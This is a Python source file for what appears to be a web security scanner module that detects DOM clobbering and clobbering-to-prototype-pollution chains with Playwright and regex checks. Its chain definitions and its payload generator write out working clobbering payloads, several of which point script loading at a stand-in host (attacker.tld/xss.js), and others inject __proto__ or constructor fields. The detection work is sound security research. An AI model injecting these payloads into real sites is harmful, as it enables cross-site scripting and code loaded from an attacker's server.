"""
DOM Clobbering Detector
-----------------------
Detects DOM clobbering vulnerabilities and identifies combined
DOM clobbering + Prototype Pollution attack chains.

DOM Clobbering: HTML elements with `id` or `name` attributes overwrite
global JavaScript variables — e.g. <form id="x"><input name="y">
clobbers window.x.y.

Combined chain (high-value finding):
  Step 1: DOM clobbering injects an object into a variable that a merge function reads
  Step 2: Merge function deep-merges the clobbered object into a target
  Step 3: The clobbered object contains __proto__ → prototype pollution occurs
  Step 4: Gadget fires → XSS

Sources:
  - PortSwigger: "DOM-clobbering strikes back"
  - LiveOverflow / Gareth Heyes research
  - DOM Invader combined clobbering+PP detection
"""

from __future__ import annotations

import asyncio
import re
from dataclasses import dataclass, field

from playwright.async_api import BrowserContext


# ── Browser-side DOM clobbering detection script ───────────────────────────────

_CLOBBER_DETECT_SCRIPT = """
(function() {
  'use strict';

  const results = {
    clobberable_globals: [],
    clobbered_ids:       [],
    clobbered_names:     [],
    pp_via_clobber:      [],
  };

  // 1. Find all elements with id/name that shadow globals
  const dangerousGlobals = [
    'location','document','window','top','parent','opener','frames',
    'XMLHttpRequest','fetch','eval','setTimeout','setInterval','Function',
    'Object','Array','JSON','Math','console','alert','confirm',
    // Common library globals
    '_','$','jQuery','Vue','React','Angular','Backbone','Lodash',
    // Config patterns
    'config','settings','options','defaults','cfg','app','site',
    'api','ajax','xhr','request','response','data','store','state',
    // Analytics
    'ga','gtag','dataLayer','_gaq','_hsq','utag','_satellite',
  ];

  // Check which ids/names could clobber dangerous globals
  const allElements = document.querySelectorAll('[id],[name]');
  for (const el of allElements) {
    const id   = el.getAttribute('id')   || '';
    const name = el.getAttribute('name') || '';

    if (id && dangerousGlobals.includes(id)) {
      results.clobbered_ids.push({ id, tag: el.tagName, html: el.outerHTML.slice(0, 200) });
    }
    if (name && dangerousGlobals.includes(name)) {
      results.clobbered_names.push({ name, tag: el.tagName, html: el.outerHTML.slice(0, 200) });
    }

    // Check for any global variable that is already clobbered
    if (id && typeof window[id] !== 'undefined' && !(window[id] instanceof Function)) {
      if (window[id] === document.getElementById(id) ||
          window[id] === document.getElementsByName(id)[0]) {
        results.clobberable_globals.push({ name: id, type: 'id', current_value: typeof window[id] });
      }
    }
  }

  // 2. Check if any clobbered element contains __proto__-accessible data
  //    (e.g. <form id=x><input name=__proto__> sets window.x.__proto__)
  const forms = document.querySelectorAll('form');
  for (const form of forms) {
    const inputs = form.querySelectorAll('[name]');
    for (const inp of inputs) {
      const n = inp.getAttribute('name');
      if (n === '__proto__' || n === 'constructor' || n === 'prototype') {
        results.pp_via_clobber.push({
          type:    'form_input_clobber',
          form_id: form.id || form.name || '<anon>',
          input:   n,
          value:   inp.value || inp.getAttribute('value') || '',
          html:    form.outerHTML.slice(0, 300),
        });
      }
    }
  }

  // 3. Test if document.getElementById clobbering would work
  //    (HTMLCollection of same-id elements → numeric access)
  const allIds = {};
  for (const el of document.querySelectorAll('[id]')) {
    const id = el.id;
    allIds[id] = (allIds[id] || 0) + 1;
  }
  for (const [id, count] of Object.entries(allIds)) {
    if (count > 1) {
      results.clobberable_globals.push({
        name:  id,
        type:  'duplicate_id',
        count,
        note:  'Multiple elements with same id — HTMLCollection clobbering possible',
      });
    }
  }

  return results;
})()
"""

# ── Patterns in HTML source for clobbering candidates ────────────────────────

_CLOBBER_HTML_PATTERNS = [
    # <form id=X><input name=Y> — classic clobber chain
    (r'<form[^>]+id=["\']?(\w+)["\']?[^>]*>.*?<input[^>]+name=["\']?(\w+)["\']?',
     "form_input_chain", "MEDIUM"),
    # id="__proto__" directly
    (r'id=["\']__proto__["\']',
     "direct_proto_id", "HIGH"),
    # name="constructor"
    (r'name=["\']constructor["\']',
     "constructor_name", "HIGH"),
    # <a id=X href=javascript:> — clobber + js: URI
    (r'<a[^>]+id=["\']?\w+["\']?[^>]+href=["\']javascript:',
     "anchor_clobber_js_uri", "HIGH"),
    # <img id=config> or similar config-named elements
    (r'<(?:img|input|form|a)[^>]+id=["\']?(?:config|settings|options|defaults|app)["\']?',
     "config_name_clobber", "MEDIUM"),
]

# ── Combined PP + Clobber chains ───────────────────────────────────────────────

_COMBINED_CHAINS = [
    {
        "id": "clobber_merge_pp",
        "name": "DOM Clobber → Merge Function → Prototype Pollution",
        "description": (
            "Inject <form id=config><input name=__proto__> to clobber window.config.__proto__. "
            "If the app does deepMerge(defaults, window.config), the clobbered __proto__ "
            "causes prototype pollution."
        ),
        "severity": "HIGH",
        "poc_html": '<form id="config"><input name="__proto__" value=\'{"polluted":"true"}\'></form>',
        "requires": ["merge_function", "user_html_injection"],
    },
    {
        "id": "clobber_script_src",
        "name": "DOM Clobber → script.src Overwrite",
        "description": (
            "Clobber a variable used as script src. "
            "e.g. <a id=config><a id=config name=url href=//attacker.tld/xss.js> "
            "If code does script.src = config.url this loads attacker JS."
        ),
        "severity": "CRITICAL",
        "poc_html": '<a id="config"><a id="config" name="url" href="//attacker.tld/xss.js">',
        "requires": ["script_src_from_config"],
    },
    {
        "id": "clobber_innerhtml",
        "name": "DOM Clobber → innerHTML Sink",
        "description": (
            "Clobber a global used as innerHTML content. "
            "<img id=x name=y> → window.x.y becomes the img element. "
            "If code does el.innerHTML = window.x.y this may execute."
        ),
        "severity": "HIGH",
        "poc_html": '<img id="template" name="html" src=x>',
        "requires": ["innerHTML_from_global"],
    },
]


# ── Result dataclasses ─────────────────────────────────────────────────────────

@dataclass
class ClobberFinding:
    type:        str
    description: str
    severity:    str
    evidence:    str
    poc_html:    str = ""
    element:     str = ""

@dataclass
class ClobberResult:
    url:               str
    findings:          list[ClobberFinding]   = field(default_factory=list)
    combined_chains:   list[dict]             = field(default_factory=list)
    clobber_count:     int                    = 0
    error:             str | None             = None

    @property
    def has_findings(self) -> bool:
        return bool(self.findings or self.combined_chains)

    @property
    def critical_count(self) -> int:
        return sum(1 for f in self.findings if f.severity == "CRITICAL")


# ── Detector ──────────────────────────────────────────────────────────────────

class DOMClobberDetector:
    """
    Detects DOM clobbering vulnerabilities and combined PP+clobber chains.
    """

    def __init__(
        self,
        context:    BrowserContext,
        timeout:    int   = 15_000,
        wait_after: float = 1.0,
    ) -> None:
        self._ctx     = context
        self._timeout = timeout
        self._wait    = wait_after

    # ── Public API ─────────────────────────────────────────────────────────────

    async def detect(self, url: str) -> ClobberResult:
        result = ClobberResult(url=url)

        await asyncio.gather(
            self._run_browser_check(url, result),
            self._run_html_source_check(url, result),
        )

        self._check_combined_chains(result)
        return result

    # ── Browser check ──────────────────────────────────────────────────────────

    async def _run_browser_check(self, url: str, result: ClobberResult) -> None:
        page = await self._ctx.new_page()
        try:
            await page.goto(url, timeout=self._timeout, wait_until="networkidle")
            await asyncio.sleep(self._wait)

            raw = await page.evaluate(_CLOBBER_DETECT_SCRIPT)
            if not isinstance(raw, dict):
                return

            for item in raw.get("clobbered_ids", []):
                result.findings.append(ClobberFinding(
                    type="clobbered_id",
                    description=f"Element id='{item['id']}' shadows global window.{item['id']}",
                    severity="MEDIUM",
                    evidence=item.get("html", "")[:200],
                    element=item.get("tag", ""),
                ))

            for item in raw.get("pp_via_clobber", []):
                result.findings.append(ClobberFinding(
                    type="pp_via_clobber",
                    description=(
                        f"<form id={item['form_id']}><input name={item['input']}> "
                        f"— DOM clobber enables __proto__ access via form.input"
                    ),
                    severity="HIGH",
                    evidence=item.get("html", "")[:200],
                    poc_html=item.get("html", "")[:200],
                ))

            result.clobber_count = (
                len(raw.get("clobbered_ids", [])) +
                len(raw.get("clobbered_names", [])) +
                len(raw.get("pp_via_clobber", []))
            )

        except Exception as exc:
            result.error = str(exc)
        finally:
            await page.close()

    # ── HTML source check ──────────────────────────────────────────────────────

    async def _run_html_source_check(self, url: str, result: ClobberResult) -> None:
        import httpx
        try:
            async with httpx.AsyncClient(verify=True, follow_redirects=True, timeout=10.0) as client:
                resp = await client.get(url)
                html = resp.text

            for pattern, finding_type, severity in _CLOBBER_HTML_PATTERNS:
                matches = re.findall(pattern, html, re.IGNORECASE | re.DOTALL)
                for match in matches[:3]:
                    evidence = str(match)[:200]
                    result.findings.append(ClobberFinding(
                        type=finding_type,
                        description=f"DOM clobber pattern '{finding_type}' in HTML source",
                        severity=severity,
                        evidence=evidence,
                    ))

        except Exception:
            pass

    # ── Combined chain analysis ────────────────────────────────────────────────

    def _check_combined_chains(self, result: ClobberResult) -> None:
        """
        If clobbering is found, check if any known combined PP+clobber chains apply.
        """
        has_clobber = bool(result.findings)
        if not has_clobber:
            return

        # All combined chains are potentially applicable when clobbering is found
        for chain in _COMBINED_CHAINS:
            result.combined_chains.append({
                "chain_id":    chain["id"],
                "name":        chain["name"],
                "description": chain["description"],
                "severity":    chain["severity"],
                "poc_html":    chain["poc_html"],
                "requires":    chain["requires"],
            })

    # ── Clobber PoC generator ──────────────────────────────────────────────────

    @staticmethod
    def generate_clobber_payloads(global_name: str) -> list[str]:
        """Generate DOM clobbering HTML payloads for a given global variable name."""
        return [
            # Single level
            f'<img id="{global_name}">',
            f'<a id="{global_name}">',
            f'<form id="{global_name}">',
            # Two-level via HTMLCollection
            f'<a id="{global_name}"><a id="{global_name}" name="url" href="//attacker.tld/xss.js">',
            f'<form id="{global_name}"><input name="url" value="//attacker.tld/xss.js">',
            # __proto__ clobber
            f'<form id="{global_name}"><input name="__proto__"><input name="polluted" value="1">',
            # constructor clobber
            f'<form id="{global_name}"><input name="constructor"><input name="prototype">',
        ]
